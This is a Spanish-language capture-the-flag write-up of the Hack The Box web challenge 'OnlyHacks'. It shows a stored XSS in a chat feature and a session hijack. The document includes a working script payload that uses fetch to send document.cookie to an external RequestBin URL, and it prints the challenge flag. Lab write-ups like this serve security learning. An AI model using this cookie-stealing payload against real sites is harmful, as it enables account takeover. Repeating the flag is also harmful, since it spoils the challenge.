___
Tags: #challengue #cwes
___

# OnlyHacks

## Información General

**- Dificultad:** Muy fácil <br>
**- Fecha de resolución:** 19/10/2026 <br>
**- Enlace:** [https://app.hackthebox.com/challenges/OnlyHacks?tab=play_challenge](https://app.hackthebox.com/challenges/OnlyHacks?tab=play_challenge) <br>

## Listado de Vulnerabilidades Identificadas

**Cross-Site Scripting (XSS) / Blind XSS:** Se detectó una vulnerabilidad de XSS en la funcionalidad de chat de la aplicación web, debido a la ausencia de una correcta sanitización y validación de las entradas de usuario. Esto permite que se inyecten y ejecuten etiquetas HTML o código JavaScript arbitrario directamente en el navegador (por ejemplo, mediante cargas útiles como `<h1>` o `<script> alert(0) </script>`).

**Falta de Protección en Cookies de Sesión (Riesgo de Robo de Sesión):** Al permitir la ejecución de scripts en el contexto del chat, un atacante puede aprovechar la vulnerabilidad XSS para exfiltrar información confidencial del almacenamiento o de las cookies de sesión (mediante peticiones `fetch` hacia servidores externos de inspección como RequestBin), logrando así un secuestro de cuenta (_Session Hijacking_).

## Reconocimiento

**HTB** nos proporciona la ip de la máquina objetivo **154.57.164.81:36045**

Voy a establecer en el fichero **/etc/hosts** la **ip de la mv objetivo**, la voy a llamar **OnlyHacks**

## Enumeración

Nos lanza la siguiente pagina web:

<p align="center">
<img src="images/OnlyHacks web.png" width="600" alt="Resultado de Nmap">
</p>

A la hora de registrar un nuevo usuario, nos pide los siguientes parámetros, los rellenamos.

<p align="center">
<img src="images/OnlyHacks register.png" width="600" alt="Resultado de Nmap">
</p>

Una vez registrado, nos aparece lo siguiente:

<p align="center">
<img src="images/OnlyHacks renata.png" width="600" alt="Resultado de Nmap">
</p>

Si nos vamos al chat de renata y probamos el siguiente comando `<h1> hola </h1>`

<p align="center">
<img src="images/OnlyHacks h1.png" width="600" alt="Resultado de Nmap">
</p>

Se realizar un alerta con código de javascript `<script> alert(0) </script>`

<p align="center">
<img src="images/OnlyHacks 0.png" width="600" alt="Resultado de Nmap">
</p>

## Explotación

Usaremos esta pagina `https://requestbin.whapi.cloud/z3sti0z3?inspect` para llevar acabo el ataque.

Esta página es un **panel de inspección de RequestBin**, una herramienta para desarrolladores diseñada para **recopilar, probar y depurar solicitudes HTTP** (como peticiones GET, POST, cabeceras y parámetros) enviadas a una URL temporal específica. En este enlace en particular (`/z3sti0z3`) se están mostrando las peticiones recientes que ha recibido ese endpoint, permitiendo ver en tiempo real detalles técnicos como la dirección IP de origen, el navegador utilizado (_User-Agent_) y los datos enviados en cada llamada.

Este tipo de scripts se utiliza comúnmente en pruebas de seguridad para demostrar vulnerabilidades de **XSS (Cross-Site Scripting)**, enviando información sensible de las cookies de una sesión a un servidor externo (en este caso, tu RequestBin). La idea es escribir tal cual este comando en el chat con renata

```
<script>fetch("http://requestbin.whapi.cloud/z3sti0z3?cookie=" + document.cookie);</script>
```

Si volvemos visitar la pagina requestbin Obtenemos la cookie sesión de Renata. Esta session se escribe...

<p align="center">
<img src="images/OnlyHacks requestbin.png" width="600" alt="Resultado de Nmap">
</p>

En primer lugar damos a **f12** - **Storage** - **session**

<p align="center">
<img src="images/OnlyHacks session.png" width="600" alt="Resultado de Nmap">
</p>

Reiniciamos la pagina.

<p align="center">
<img src="images/OnlyHacks flag.png" width="600" alt="Resultado de Nmap">
</p>

Obtenemos la flag **HTB{d0nt_trust_str4ng3r5_bl1ndly}** del desafío.

## Conclusión

El desafío _OnlyHacks_ (catalogado con una dificultad "Muy fácil") ilustra cómo una deficiente gestión de las entradas y salidas de datos en un sistema de mensajería o chat puede derivar en una vulnerabilidad crítica de XSS.
